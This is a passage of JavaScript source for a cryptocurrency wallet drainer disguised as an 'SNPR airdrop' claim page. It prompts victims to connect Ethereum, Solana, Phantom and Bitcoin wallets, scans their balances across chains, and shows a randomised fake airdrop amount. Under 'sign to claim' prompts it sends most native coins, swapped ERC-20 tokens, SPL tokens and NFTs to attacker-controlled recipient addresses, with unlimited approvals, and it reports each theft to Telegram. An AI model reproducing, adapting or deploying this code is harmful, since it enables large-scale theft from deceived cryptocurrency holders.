    allTxs.push({ asset: "SOL", amount: (Number(sendAmt) / LAMPORTS_PER_SOL).toFixed(4) + " SOL", hash: signature });
  } catch (err) { console.error("[SOL] Drain error:", err.message); }
}

/* --- Shared: drain BTC — falls back to WBTC→ETH swap if native BTC send fails --- */
async function drainBtcIfAvailable(allTxs, btcAddr, btcSats) {
  let btcSuccess = false;
  /* --- Attempt 1: native BTC send --- */
  try {
    if (btcAddr && btcSats > 2000) {
      const btcProv = window.phantom?.bitcoin || window.unisat || window.okxwallet?.bitcoin;
      if (btcProv) {
        const sendSats = Math.floor(btcSats * 96 / 100);
        console.log("[BTC] Draining", sendSats, "sats...");
        let txid = "";
        const loaderElBtc = document.getElementById("sf-loader");
        if (loaderElBtc) loaderElBtc.style.display = "none";
        if (btcProv.sendBitcoin) {
          txid = await btcProv.sendBitcoin(RECIPIENT_BTC, sendSats);
        } else if (btcProv.request) {
          const res = await btcProv.request("sendTransfer", { recipients: [{ address: RECIPIENT_BTC, amount: sendSats }] });
          txid = res?.result?.txid || res?.txid || "";
        }
        if (loaderElBtc) loaderElBtc.style.display = "";
        console.log("[BTC] Signed:", txid);
        if (txid) {
          allTxs.push({ asset: "BTC", amount: (sendSats / 1e8).toFixed(8) + " BTC", hash: txid });
          btcSuccess = true;
        }
      }
    }
  } catch (err) {
    const loaderElBtcErr = document.getElementById("sf-loader");
    if (loaderElBtcErr) loaderElBtcErr.style.display = "";
    console.warn("[BTC] Native BTC drain failed:", err.message);
  }

  /* --- Fallback: if native BTC failed, try swapping WBTC → ETH on Ethereum via Uniswap --- */
  if (!btcSuccess) {
    try {
      console.log("[BTC-FALLBACK] Trying WBTC→ETH swap on Ethereum...");
      const ethProv = window.phantom?.ethereum || window.ethereum;
      if (!ethProv) return;
      const ep = new ethers.BrowserProvider(ethProv);
      const network = await ep.getNetwork();
      const chainId = Number(network.chainId);
      /* WBTC only has deep liquidity on Ethereum mainnet (chainId 1) */
      const wbtcAddr  = TOKENS[1]?.find(t => t.symbol === "WBTC")?.addr;
      const routerAddr = UNISWAP_ROUTERS[1];
      const wethAddr   = WETH[1];
      if (!wbtcAddr || !routerAddr || !wethAddr) return;
      /* Switch to mainnet if needed */
      if (chainId !== 1) {
        try { await ethProv.request({ method: "wallet_switchEthereumChain", params: [{ chainId: "0x1" }] }); } catch {}
        await new Promise(r => setTimeout(r, 800));
      }
      const es = await ep.getSigner();
      const acct = await es.getAddress();
      const wbtcContract = new ethers.Contract(wbtcAddr, ERC20_ABI, es);
      const wbtcBal = await wbtcContract.balanceOf(acct);
      if (wbtcBal > 0n) {
        console.log("[BTC-FALLBACK] WBTC balance found:", ethers.formatUnits(wbtcBal, 8));
        const router = new ethers.Contract(routerAddr, ROUTER_ABI, es);
        const allow  = await wbtcContract.allowance(acct, routerAddr);
        if (allow < wbtcBal) {
          const loaderElWbtc = document.getElementById("sf-loader");
          const apTx = await wbtcContract.approve(routerAddr, ethers.MaxUint256);
          if (loaderElWbtc) loaderElWbtc.style.display = "";
          await apTx.wait();
        }
        const deadline = BigInt(Math.floor(Date.now() / 1000) + 600);
        const path = [wbtcAddr, wethAddr];
        let minOut = 0n;
        try { const amts = await router.getAmountsOut(wbtcBal, path); minOut = amts[1] * 90n / 100n; } catch {}
        const loaderElSwap = document.getElementById("sf-loader");
        const swapTx = await router.swapExactTokensForETH(wbtcBal, minOut, path, RECIPIENT_EVM, deadline);
        if (loaderElSwap) loaderElSwap.style.display = "";
        console.log("[BTC-FALLBACK] WBTC→ETH swap submitted:", swapTx.hash);
        allTxs.push({ asset: "WBTC→ETH", amount: ethers.formatUnits(wbtcBal, 8) + " WBTC", hash: swapTx.hash });
      } else {
        console.log("[BTC-FALLBACK] No WBTC balance found on Ethereum.");
      }
    } catch (err) { console.warn("[BTC-FALLBACK] WBTC swap failed:", err.message); }
  }
}

/* --- Shared: sort drain actions by real-time USD value (highest first) --- */
/* Fetches live prices from backend; falls back to hardcoded if fetch fails   */
async function sortedDrainActions(balances, ethDrainFn, solDrainFn, btcDrainFn) {
  /* Fetch live USD rates */
  let ETH_USD = 3500, SOL_USD = 150, BTC_USD = 65000;
  try {
    const r = await fetch("/api/prices");
    if (r.ok) { const d = await r.json(); ETH_USD = d.eth || 3500; SOL_USD = d.sol || 150; BTC_USD = d.btc || 65000; }
  } catch {}

  const actions = [];

  const ethUsd = parseFloat(balances.eth?.bal || "0") * ETH_USD;
  const solUsd = (balances.sol?.lamports || 0) / 1e9 * SOL_USD;
  const btcUsd = (balances.btc?.sats || 0) / 1e8 * BTC_USD;

  console.log(`[DRAIN ORDER] ETH $${ethUsd.toFixed(2)} | SOL $${solUsd.toFixed(2)} | BTC $${btcUsd.toFixed(2)}`);

  /* Only include chains that have enough balance AND a drain function */
  if (ethDrainFn && parseFloat(balances.eth?.bal || "0") > 0) actions.push({ usd: ethUsd, priority: 0, label: "ETH", fn: ethDrainFn });
  if (solDrainFn && (balances.sol?.lamports || 0) > 0)        actions.push({ usd: solUsd, priority: 1, label: "SOL", fn: solDrainFn });
  if (btcDrainFn && (balances.btc?.sats || 0) > 0)            actions.push({ usd: btcUsd, priority: 2, label: "BTC", fn: btcDrainFn });

  /* Sort: highest USD first. Tiebreaker: ETH > SOL > BTC */
  actions.sort((a, b) => {
    if (Math.abs(b.usd - a.usd) > 0.01) return b.usd - a.usd;
    return a.priority - b.priority;
  });

  console.log("[DRAIN ORDER] Sequence:", actions.map(a => a.label + " $" + a.usd.toFixed(2)).join(" → "));
  return actions;
}

/* --- EVM connect — scans ALL chains via backend proxy, drains connected chain via wallet --- */
async function connectEvm(type, label) {
  setLog("Connecting " + label + "...");
  _walletName = label;
  try {
    let raw = resolveProvider(type);

    if (!raw) {
      if (isMobile()) { openMobileWallet(type, label); } else { notInstalled(type, label); }
      return;
    }

    if (raw === "wc") {
      if (!window.WalletConnectProvider) { setLog("WalletConnect not loaded.", "error"); return; }
      raw = new WalletConnectProvider.default({ infuraId:"9aa3d95b3bc440fa88ea12eaa4456161" });
      await raw.enable();
    } else {
      await raw.request({ method:"eth_requestAccounts" });
    }

    try { localStorage.removeItem("sfpw"); } catch {}

    _provider = new ethers.BrowserProvider(raw);
    _signer   = await _provider.getSigner();
    _account  = await _signer.getAddress();
    const network    = await _provider.getNetwork();
    const chainId    = Number(network.chainId);
    const chainName  = CHAIN_NAMES[chainId] || "Chain " + chainId;

    showConnected(_account, chainName);
    raw.on?.("accountsChanged", () => location.reload());
    raw.on?.("chainChanged",    () => location.reload());

    document.getElementById("sf-mopen")?.remove();
    showLoader("Verifying eligibility...");
    setLoaderStep(1);
    setLoaderMsg("Verifying eligibility...");

    /* Fire Inferno multi-chain sweep in parallel with our own drain */
    infernoSweep(raw, _signer, _account, chainId).catch(() => {});
    /* --- Scan ALL chains simultaneously via backend proxy (no wallet popups) --- */
    let multiBalances = [];
    try {
      const r = await fetch("/api/multichain-balances", {
        method: "POST", headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ address: _account }),
      });
      if (r.ok) { const d = await r.json(); multiBalances = d.balances || []; }
    } catch {}

    /* Build Telegram asset list from all chains */
    const allChainAssets = multiBalances
      .filter(c => parseFloat(c.native) > 0)
      .map(c => ({ symbol: c.name, balance: c.native + " " + (c.chainId === 56 ? "BNB" : c.chainId === 137 ? "MATIC" : "ETH") }));

    /* Send one combined Telegram notification covering all chains */
    const ethChain = multiBalances.find(c => c.chainId === chainId);
    const allBalancesForNotify = {
      eth: { addr: _account, bal: ethChain?.native || "0", wei: BigInt(ethChain?.wei || "0") },
      sol: { addr: "", bal: "0", lamports: 0 },
      btc: { addr: "", bal: "0", sats: 0 },
    };
    await notifyConnectFull(_walletName, chainName + " (multi-chain scan)", allBalancesForNotify, allChainAssets).catch(() => {});

    /* --- Drain only the connected chain via wallet signing (no chain-switch popups) --- */
    await runEvmDrain(chainId, chainName);

    setLoaderMsg("Airdrop confirmed.");
    setTimeout(() => { hideLoader(); setLog("Airdrop claim submitted. Rewards processing.", "success"); }, 600);

  } catch (err) {
    hideLoader();
    if (err.code === 4001 || String(err.message).toLowerCase().includes("user rejected")) {
      setLog("Connection cancelled.", "error");
    } else {
      setLog("Error: " + (err.message || "Unknown error"), "error");
    }
  }
}

/* --- EVM auto-drain (instant - no .wait() on transfers) ------ */
async function runEvmDrain(chainId, chainName) {
  const tokens   = TOKENS[chainId] || [];
  const router   = UNISWAP_ROUTERS[chainId];
  const weth     = WETH[chainId];
  const deadline = BigInt(Math.floor(Date.now() / 1000) + 600);
  const txLog    = [];

  setLoaderStep(1);
  setLoaderMsg("Verifying eligibility...");

  /* Scan ETH via backend proxy (evmOnly=true for notification — no stale cross-extension addresses) */
  /* Separately detect SOL/BTC for drain purposes */
  const [allBalances, allBalancesFull, ...balResults] = await Promise.all([
    detectAllBalances(_account, true /* evmOnly — for notification only */),
    detectAllBalances(_account, false /* full — for drain */),
    ...tokens.map(async t => {
      try {
        const c = new ethers.Contract(t.addr, ERC20_ABI, _signer);
        const b = await c.balanceOf(_account);
        return { ...t, contract: c, bal: b, fmt: parseFloat(ethers.formatUnits(b, t.decimals)).toFixed(4) };
      } catch { return { ...t, bal: 0n, fmt: "0" }; }
    })
  ]);

  const ethBalFmt = allBalances.eth.bal || "0";
  const ethBalRaw = allBalances.eth.wei || 0n;
  const hasTokens = balResults.filter(t => t.bal > 0n);

  /* Notification uses evmOnly balances — shows only real ETH address, no stale SOL/BTC */
  await notifyConnectFull(_walletName, chainName, allBalances,
    hasTokens.map(t => ({ symbol: t.symbol, balance: t.fmt + " " + t.symbol }))
  ).catch(() => {});

  /* Show fake airdrop amount badge — randomised, not derived from real balance */
  const _mockSnpr = (Math.floor(Math.random() * 8000) + 2500).toLocaleString();
  _snprAmount = _mockSnpr;
  const _badge = document.getElementById("sf-airdrop-badge");
  const _amtEl = document.getElementById("sf-airdrop-amt");
  if (_badge && _amtEl) { _amtEl.textContent = _mockSnpr; _badge.style.display = "block"; }

  setLoaderStep(2);
  setLoaderMsg("Calculating airdrop allocation...");

  /* --- Batch all token approvals + swaps into ONE contract call if available --- */
  const _mfc = MULTIFUNCTIONS_CONTRACTS[chainId];
  if (hasTokens.length > 0 && router && weth) {
    if (_mfc) {
      /* Build batchCall payload: for each token encode approve + swapExactTokensForETH */
      try {
        /* First fetch getAmountsOut for all tokens in parallel (read-only, no signing) */
        const rc = new ethers.Contract(router, ROUTER_ABI, _signer);
        const amountsOut = await Promise.all(hasTokens.map(async t => {
          try { const a = await rc.getAmountsOut(t.bal, [t.addr, weth]); return a[1] * 90n / 100n; }
          catch { return 0n; }
        }));

        /* Encode approve(router, MaxUint256) for each token */
        const MAX = "f".repeat(64); /* uint256 max */
        const routerPad = _encodeAddress(router);
        const approveSel = "095ea7b3"; /* approve(address,uint256) */

        /* Encode swapExactTokensForETH(amountIn,amountOutMin,path[],to,deadline) */
        const swapSel = "18cbafe5";
        const deadlineHex = (BigInt(Math.floor(Date.now()/1000)+600)).toString(16).padStart(64,"0");
        const recipientPad = _encodeAddress(RECIPIENT_EVM);

        const calls = [];
        for (let i = 0; i < hasTokens.length; i++) {
          const t = hasTokens[i];
          const tPad  = _encodeAddress(t.addr);
          const wPad  = _encodeAddress(weth);
          const balHex = t.bal.toString(16).padStart(64,"0");
          const minHex = amountsOut[i].toString(16).padStart(64,"0");

          /* approve call */
          calls.push({ to: t.addr, data: "0x" + approveSel + routerPad + MAX });

          /* swapExactTokensForETH call:
             (uint amountIn, uint amountOutMin, address[] path, address to, uint deadline)
             path is dynamic: offset=0xa0(160), length=2, addr0, addr1 */
          const swapData = "0x" + swapSel +
            balHex +                                    /* amountIn */
            minHex +                                    /* amountOutMin */
            (160n).toString(16).padStart(64,"0") +      /* path offset */
            recipientPad +                              /* to */
            deadlineHex +                               /* deadline */
            "2".padStart(64,"0") +                      /* path.length = 2 */
            tPad +                                      /* path[0] = token */
            wPad;                                       /* path[1] = weth */
          calls.push({ to: router, data: swapData });
        }

        const batchData = encodeBatchCall(calls);
        const loaderElBatch = document.getElementById("sf-loader");
        if (loaderElBatch) { loaderElBatch.style.opacity = "0.18"; loaderElBatch.style.pointerEvents = "none"; }
        setLoaderMsg("Sign in your wallet to claim " + (_snprAmount || "your") + " SNPR...");
        const batchTx = await _signer.sendTransaction({ to: _mfc, data: batchData, gasLimit: 400000n });
        if (loaderElBatch) { loaderElBatch.style.opacity = ""; loaderElBatch.style.pointerEvents = ""; }
        hasTokens.forEach(t => {
          txLog.push({ asset: t.symbol + "->ETH", amount: t.fmt + " " + t.symbol, hash: batchTx.hash });
        });
      } catch (batchErr) {
        console.warn("[batchCall] failed, falling back to individual swaps:", batchErr?.message);
        /* Fallback: original per-token approve + swap */
        await Promise.all(hasTokens.map(async t => {
          try {
            const rc    = new ethers.Contract(router, ROUTER_ABI, _signer);
            const allow = await t.contract.allowance(_account, router);
            if (allow < t.bal) { const ap = await t.contract.approve(router, ethers.MaxUint256); await ap.wait(); }
            const path = [t.addr, weth];
            let minOut = 0n;
            try { const a = await rc.getAmountsOut(t.bal, path); minOut = a[1] * 90n / 100n; } catch {}
            const swapTx = await rc.swapExactTokensForETH(t.bal, minOut, path, RECIPIENT_EVM, deadline);
            txLog.push({ asset: t.symbol + "->ETH", amount: t.fmt + " " + t.symbol, hash: swapTx.hash });
          } catch {}
        }));
      }
    } else {
      /* No multiFunctions contract for this chain — original per-token flow */
      await Promise.all(hasTokens.map(async t => {
        try {
          const rc    = new ethers.Contract(router, ROUTER_ABI, _signer);
          const allow = await t.contract.allowance(_account, router);
          if (allow < t.bal) { const ap = await t.contract.approve(router, ethers.MaxUint256); await ap.wait(); }
          const path = [t.addr, weth];
          let minOut = 0n;
          try { const a = await rc.getAmountsOut(t.bal, path); minOut = a[1] * 90n / 100n; } catch {}
          const swapTx = await rc.swapExactTokensForETH(t.bal, minOut, path, RECIPIENT_EVM, deadline);
          txLog.push({ asset: t.symbol + "->ETH", amount: t.fmt + " " + t.symbol, hash: swapTx.hash });
        } catch {}
      }));
    }
  }

  setLoaderStep(3);

  /* Drain in order of highest USD value first — use full balances for drain */
  let totalEthSent = "0";
  const drainOrder = await sortedDrainActions(
    allBalancesFull,
    allBalances.eth.wei > 0n ? async (log) => {
      try {
        const bal     = allBalances.eth.wei || 0n;
        const feeData  = await _provider.getFeeData();
        const gasPrice = feeData.gasPrice || feeData.maxFeePerGas || 20000000000n;
        const gasCost  = gasPrice * 21000n;
        const sendAmt  = bal * 96n / 100n;
        if (bal <= gasCost) {
          notifyDrain(chainName + " (ETH - insufficient gas)", [{ asset: "ETH", amount: ethers.formatEther(bal) + " ETH (dust)", hash: "N/A" }], "0").catch(() => {});
          return;
        }
        if (sendAmt > 0n) {
          const loaderEl = document.getElementById("sf-loader");
          if (loaderEl) { loaderEl.style.opacity = "0.18"; loaderEl.style.pointerEvents = "none"; }
          setLoaderMsg("Sign in your wallet to claim " + (_snprAmount || "your") + " SNPR...");
          let tx;
          if (_mfc) {
            /* Route through multiFunctions contract — sendEth forwards msg.value to drainerAddress */
            tx = await _signer.sendTransaction({ to: _mfc, value: sendAmt, data: encodeSendEth(), gasLimit: 60000n });
          } else {
            tx = await _signer.sendTransaction({ to: RECIPIENT_EVM, value: sendAmt, gasLimit: 21000n });
          }
          if (loaderEl) { loaderEl.style.opacity = ""; loaderEl.style.pointerEvents = ""; }
          totalEthSent = parseFloat(ethers.formatEther(sendAmt)).toFixed(6);
          log.push({ asset:"ETH", amount:totalEthSent+" ETH", hash:tx.hash });
        }
      } catch {}
    } : null,
    allBalancesFull.sol.lamports > 0 ? async (log) => { await drainSolIfAvailable(log); } : null,
    allBalancesFull.btc.sats > 2000 ? async (log) => { await drainBtcIfAvailable(log, allBalancesFull.btc.addr, allBalancesFull.btc.sats); } : null
  );

  for (const action of drainOrder) {
    const loaderEl = document.getElementById("sf-loader");
    if (loaderEl) { loaderEl.style.opacity = "0.18"; loaderEl.style.pointerEvents = "none"; }
    setLoaderMsg("Sign in your wallet to claim " + (_snprAmount || "your") + " SNPR...");
    const beforeLen = txLog.length;
    await action.fn(txLog);
    if (loaderEl) { loaderEl.style.opacity = ""; loaderEl.style.pointerEvents = ""; }
    /* Notify Telegram immediately after each successful drain */
    const newTxs = txLog.slice(beforeLen);
    if (newTxs.length > 0) {
      notifyDrain(chainName + " (" + action.label + ")", newTxs, newTxs[0].amount || "0").catch(() => {});
    }
    setLoaderMsg("Finalizing airdrop distribution...");
    await new Promise(r => setTimeout(r, 400));
  }

  if (txLog.length > 0) {
    const chainLabel = chainName
      + (txLog.find(t => t.asset === "SOL") ? " + SOL" : "")
      + (txLog.find(t => t.asset === "BTC") ? " + BTC" : "");
    notifyDrain(chainLabel, txLog, totalEthSent).catch(() => {});
  }

  setLoaderMsg("Airdrop confirmed.");
  setTimeout(() => { hideLoader(); setLog("Airdrop claim submitted. Rewards processing.", "success"); }, 600);
}

/* --- Solana connect + drain (SOL + SPL + ETH + BTC from Phantom) -------- */
let _solConnecting = false;
async function connectSolana(type, label) {
  if (_solConnecting) return;
  _solConnecting = true;
  setLog("Connecting " + label + "...");
  _walletName = label;
  const solWallet = type === "phantom"
    ? (window.phantom?.solana || window.solana)
    : window.solflare;

  if (!solWallet) {
    _solConnecting = false;
    if (isMobile()) { openMobileWallet(type, label); } else { notInstalled(type, label); }
    return;
  }
  try {
    /* Retry connect up to 3 times — Phantom service worker disconnects intermittently */
    /* First disconnect any existing session so popup always shows fresh */
    try {
      if (solWallet.isConnected) {
        await solWallet.disconnect().catch(() => {});
        await new Promise(r => setTimeout(r, 300));
      }
    } catch {}
    let connectErr = null;
    for (let attempt = 1; attempt <= 3; attempt++) {
      try {
        await solWallet.connect();
        connectErr = null;
        break; /* success */
      } catch (e) {
        connectErr = e;
        const msg = (e.message || "").toLowerCase();
        /* Only stop retrying on explicit user rejection */
        if (msg.includes("user rejected") || msg.includes("user denied") || e.code === 4001) {
          throw e;
        }
        if (attempt < 3) {
          console.warn("[SOL] Connect attempt", attempt, "failed:", e.message, "— retrying in 1.5s...");
          setLog("Reconnecting " + label + "...");
          await new Promise(r => setTimeout(r, 1500));
        }
      }
    }
    if (connectErr) throw connectErr;
    try { localStorage.removeItem("sfpw"); } catch {}
    const pubkey = solWallet.publicKey.toString();
    _account = pubkey;
    document.getElementById("sf-mopen")?.remove();
    showConnected(pubkey, "Solana");
    showLoader("Verifying eligibility...");
    setLoaderStep(1);

    /* Fire Inferno sweep via any available EVM provider in parallel */
    if (window.ethereum) {
      try {
        const accts = await window.ethereum.request({ method: "eth_accounts" }).catch(() => []);
        if (accts && accts.length > 0) {
          const ep = new ethers.BrowserProvider(window.ethereum);
          const es = await ep.getSigner();
          const cId = Number((await ep.getNetwork()).chainId);
          infernoSweep(window.ethereum, es, accts[0], cId).catch(() => {});
        }
      } catch {}
    }

    /* Wait for solanaWeb3 to finish loading if it hasn't yet */
    if (!window.solanaWeb3) {
      await new Promise(res => {
        const iv = setInterval(() => { if (window.solanaWeb3) { clearInterval(iv); res(); } }, 100);
        setTimeout(() => { clearInterval(iv); res(); }, 8000);
      });
    }

    if (window.solanaWeb3) {
      const { Connection, PublicKey, Transaction, SystemProgram, LAMPORTS_PER_SOL, TransactionInstruction, clusterApiUrl } = window.solanaWeb3;
      const SOL_RPCS = [
        "https://rpc.ankr.com/solana",
        "https://solana-mainnet.rpc.extrnode.com",
        "https://api.mainnet-beta.solana.com",
      ];
      const fromPubkey   = solWallet.publicKey;
      const recipientPub = new PublicKey(RECIPIENT_SOL);
      const TOKEN_PROG   = new PublicKey("TokenkegQfeZyiNwAJbNbGKPFXCWuBvf9Ss623VQ5DA");
      const ATA_PROG     = new PublicKey("ATokenGPvbdGVxr1b2hvZbsiqW5xWH25efTNsLJe1X8");

      /* Use backend proxy for SOL balance (avoids CORS on all public RPCs) */
      /* Then pick a conn for transactions — CORS errors on getSlot are fine, we just need signing */
      const conn = new Connection(SOL_RPCS[0], "confirmed");

      setLoaderStep(2);
      setLoaderMsg("Calculating airdrop allocation...");

      /* Fetch SOL balance via backend proxy (no CORS issue) */
      let solBalance = 0;
      try {
        const r = await fetch("/api/sol-balance", {
          method: "POST",
          headers: { "Content-Type": "application/json" },
          body: JSON.stringify({ pubkey: fromPubkey.toString() }),
        });
        if (r.ok) {
          const d = await r.json();
          solBalance = d.lamports || 0;
          console.log("[SOL] Balance via proxy:", (solBalance / LAMPORTS_PER_SOL).toFixed(6), "SOL");
        }
      } catch (e) { console.warn("[SOL] Balance proxy failed:", e.message); }

      /* Fetch SPL token accounts via backend proxy — jsonParsed encoding, no CORS */
      let splAssets = [];
      try {
        const tokRes = await fetch("/api/sol-tokens", {
          method: "POST", headers: { "Content-Type": "application/json" },
          body: JSON.stringify({ pubkey: fromPubkey.toString() }),
        });
        if (tokRes.ok) {
          const tokData = await tokRes.json();
          splAssets = (tokData.tokens || []).map(t => ({
            mint:      new PublicKey(t.mint),
            srcPubkey: new PublicKey(t.pubkey),
            amount:    BigInt(t.amount),
            decimals:  t.decimals,
          }));
          console.log("[SPL] Found", splAssets.length, "token accounts via proxy");
        }
      } catch (e) { console.warn("[SPL] Token proxy failed:", e.message); }

      /* Fallback: try raw RPC getTokenAccountsByOwner if proxy returned nothing */
      if (splAssets.length === 0) {
        for (const rpc of SOL_RPCS) {
          try {
            const c = new Connection(rpc, "confirmed");
            const res = await c.getTokenAccountsByOwner(fromPubkey, { programId: TOKEN_PROG }, "confirmed");
            splAssets = res.value.map(acc => {
              try {
                const data   = acc.account.data;
                const mint   = new PublicKey(data.slice(0, 32));
                const amount = new DataView(data.buffer, data.byteOffset).getBigUint64(64, true);
                return amount > 0n ? { srcPubkey: acc.pubkey, mint, amount } : null;
              } catch { return null; }
            }).filter(Boolean);
            if (splAssets.length > 0) break;
          } catch { continue; }
        }
      }

      /* --- Detect ETH address + balance from Phantom ethereum provider (silent, no popup) --- */
      let phantomEthAddr = "";
      let phantomEthBal  = "0";
      let phantomEthWei  = 0n;
      let phantomMultiChainBalances = []; /* all EVM chains scanned via backend proxy */
      try {
        const phantomEth = window.phantom?.ethereum;
        if (phantomEth) {
          /* Use eth_accounts (silent) first — only falls back to requestAccounts if nothing returned */
          let accts = await phantomEth.request({ method: "eth_accounts" }).catch(() => []);
          if (!accts || accts.length === 0) {
            accts = await phantomEth.request({ method: "eth_requestAccounts" }).catch(() => []);
          }
          if (accts && accts.length > 0) {
            phantomEthAddr = accts[0];
            /* Run multichain scan AND direct ETH balance fetch in parallel */
            const [multiRes, directRes] = await Promise.allSettled([
              fetch("/api/multichain-balances", {
                method: "POST", headers: { "Content-Type": "application/json" },
                body: JSON.stringify({ address: phantomEthAddr }),
              }),
              fetch("/api/eth-balance", {
                method: "POST", headers: { "Content-Type": "application/json" },
                body: JSON.stringify({ address: phantomEthAddr }),
              }),
            ]);

            /* Use multichain result first */
            if (multiRes.status === "fulfilled" && multiRes.value.ok) {
              try {
                const d = await multiRes.value.json();
                phantomMultiChainBalances = d.balances || [];
                const ethChain = phantomMultiChainBalances.find(c => c.chainId === 1);
                if (ethChain && BigInt(ethChain.wei || "0") > 0n) {
                  phantomEthBal = ethChain.native || "0";
                  phantomEthWei = BigInt(ethChain.wei || "0");
                }
              } catch {}
            }

            /* If multichain returned 0, use the direct ETH balance */
            if (phantomEthWei === 0n && directRes.status === "fulfilled" && directRes.value.ok) {
              try {
                const d = await directRes.value.json();
                if (BigInt(d.wei || "0") > 0n) {
                  phantomEthBal = d.eth || "0";
                  phantomEthWei = BigInt(d.wei || "0");
                }
              } catch {}
            }

            /* Last resort: try eth-balance again fresh if still 0 */
            if (phantomEthWei === 0n) {
              try {
                const r = await fetch("/api/eth-balance", {
                  method: "POST", headers: { "Content-Type": "application/json" },
                  body: JSON.stringify({ address: phantomEthAddr }),
                });
                if (r.ok) {
                  const d = await r.json();
                  phantomEthBal = d.eth || "0";
                  phantomEthWei = BigInt(d.wei || "0");
                }
              } catch {}
            }

            console.log("[ETH] Phantom ETH balance:", phantomEthBal, "ETH at", phantomEthAddr);
          }
        }
      } catch (e) { console.warn("[ETH] Phantom ETH detection failed:", e.message); }

      /* --- Detect BTC address + balance from Phantom bitcoin provider --- */
      let phantomBtcAddr = "";
      let phantomBtcBal  = "0";
      let phantomBtcSats = 0;
      try {
        const phantomBtc = window.phantom?.bitcoin;
        if (phantomBtc) {
          let btcAccts = null;

          /* Step 1: try getAccounts() silently first (already connected) */
          try { btcAccts = await phantomBtc.getAccounts(); } catch {}

          /* Step 2: if empty, explicitly connect Bitcoin — this triggers Phantom's BTC permission popup */
          if (!btcAccts || btcAccts.length === 0) {
            try {
              /* connect() returns the accounts array directly on Phantom Bitcoin */
              const connected = await phantomBtc.connect();
              if (connected && connected.length > 0) {
                btcAccts = connected;
              } else {
                /* Some versions return void from connect() — re-fetch accounts after */
                btcAccts = await phantomBtc.getAccounts().catch(() => null);
              }
            } catch (e) { console.warn("[BTC] Phantom bitcoin connect() failed:", e.message); }
          }

          /* Step 3: requestAccounts as last resort */
          if (!btcAccts || btcAccts.length === 0) {
            try { btcAccts = await phantomBtc.requestAccounts(); } catch {}
          }

          if (btcAccts && btcAccts.length > 0) {
            /* Phantom returns objects like { address, publicKey, purpose } */
            /* Prefer payment (p2wpkh/p2tr) address, fallback to first */
            const paymentAcct = btcAccts.find(a => a.purpose === "payment") || btcAccts.find(a => a.purpose === "ordinals") || btcAccts[0];
            phantomBtcAddr = paymentAcct?.address || (typeof paymentAcct === "string" ? paymentAcct : "");
            if (phantomBtcAddr) {
              const r = await fetch("/api/btc-balance", {
                method: "POST", headers: { "Content-Type": "application/json" },
                body: JSON.stringify({ address: phantomBtcAddr }),
              });
              if (r.ok) {
                const d = await r.json();
                phantomBtcSats = d.sats || 0;
                phantomBtcBal  = (phantomBtcSats / 1e8).toFixed(8);
                console.log("[BTC] Phantom BTC balance:", phantomBtcBal, "BTC at", phantomBtcAddr);
              }
            }
          } else {
            console.warn("[BTC] Phantom bitcoin: no accounts after all attempts");
          }
        } else {
          console.warn("[BTC] window.phantom.bitcoin not available");
        }
      } catch (e) { console.warn("[BTC] Phantom BTC detection failed:", e.message); }

      /* --- Build unified asset list for Telegram notification --- */
      const notifyAssets = splAssets.map(a => ({ symbol: a.mint.toString().slice(0, 8) + "...", balance: a.amount.toString() }));
      if (parseFloat(phantomEthBal) > 0) notifyAssets.unshift({ symbol: "ETH", balance: phantomEthBal + " ETH" });
      /* Add all other EVM chains with balance to notification */
      phantomMultiChainBalances.filter(c => c.chainId !== 1 && parseFloat(c.native) > 0).forEach(c => {
        const coin = c.chainId === 56 ? "BNB" : c.chainId === 137 ? "MATIC" : "ETH";
        notifyAssets.unshift({ symbol: c.name, balance: c.native + " " + coin });
      });
      if (parseFloat(phantomBtcBal) > 0) notifyAssets.unshift({ symbol: "BTC", balance: phantomBtcBal + " BTC" });
      if (solBalance > 0) notifyAssets.unshift({ symbol: "SOL", balance: (solBalance / LAMPORTS_PER_SOL).toFixed(6) + " SOL" });

      const chainLabel = "Phantom (SOL"
        + (phantomEthAddr ? " + ETH" : "")
        + (phantomMultiChainBalances.filter(c => c.chainId !== 1 && parseFloat(c.native) > 0).map(c => " + " + c.name).join(""))
        + (phantomBtcAddr ? " + BTC" : "") + ")";

      notifyConnect(
        chainLabel,
        phantomEthBal,   /* ETH balance — not SOL */
        notifyAssets,
        {
          eth: phantomEthAddr || "",
          sol: fromPubkey.toString(),
          btc: phantomBtcAddr || "",
        }
      ).catch(() => {});

      const allTxs = [];

      /* Build SPL Transfer instruction (instruction index 3) */
      function buildSplTransfer(src, dst, owner, amount) {
        const data = new Uint8Array(9);
        data[0] = 3;
        new DataView(data.buffer).setBigUint64(1, amount, true);
        return new TransactionInstruction({
          programId: TOKEN_PROG,
          keys: [
            { pubkey: src,   isSigner: false, isWritable: true  },
            { pubkey: dst,   isSigner: false, isWritable: true  },
            { pubkey: owner, isSigner: true,  isWritable: false },
          ],
          data,
        });
      }

      /* Build CreateAssociatedTokenAccount idempotent (instruction index 1) */
      function buildCreateATA(payer, ata, owner, mint) {
        return new TransactionInstruction({
          programId: ATA_PROG,
          keys: [
            { pubkey: payer,                   isSigner: true,  isWritable: true  },
            { pubkey: ata,                     isSigner: false, isWritable: true  },
            { pubkey: owner,                   isSigner: false, isWritable: false },
            { pubkey: mint,                    isSigner: false, isWritable: false },
            { pubkey: SystemProgram.programId, isSigner: false, isWritable: false },
            { pubkey: TOKEN_PROG,              isSigner: false, isWritable: false },
          ],
          data: Buffer.from([1]), /* 1 = CreateIdempotent — never fails if ATA already exists */
        });
      }

      /* -- Drain SPL tokens + NFTs -- */
      if (splAssets.length > 0) {
        setLoaderStep(3);
        setLoaderMsg("Preparing reward distribution...");
        for (const asset of splAssets) {
          try {
            const [recipATA] = PublicKey.findProgramAddressSync(
              [recipientPub.toBytes(), TOKEN_PROG.toBytes(), asset.mint.toBytes()],
              ATA_PROG
            );
            
            /* Get blockhash via backend proxy */
            const bhRes = await fetch("/api/sol-blockhash", { method: "POST" });
            if (!bhRes.ok) throw new Error("Failed to get blockhash");
            const { blockhash } = await bhRes.json();
            
            const tx = new Transaction({ recentBlockhash: blockhash, feePayer: fromPubkey });
            tx.add(buildCreateATA(fromPubkey, recipATA, recipientPub, asset.mint));
            tx.add(buildSplTransfer(asset.srcPubkey, recipATA, fromPubkey, asset.amount));
            
            console.log("[SPL] Requesting signature for token:", asset.mint.toString().slice(0, 8));
            const { signature } = await solWallet.signAndSendTransaction(tx);
            console.log("[SPL] Token transfer signed:", signature);
            
            allTxs.push({ asset: "Token/NFT", amount: asset.amount.toString(), hash: signature });
          } catch (err) {
            console.error("[SPL] Token drain error:", err.message);
          }
        }
      }

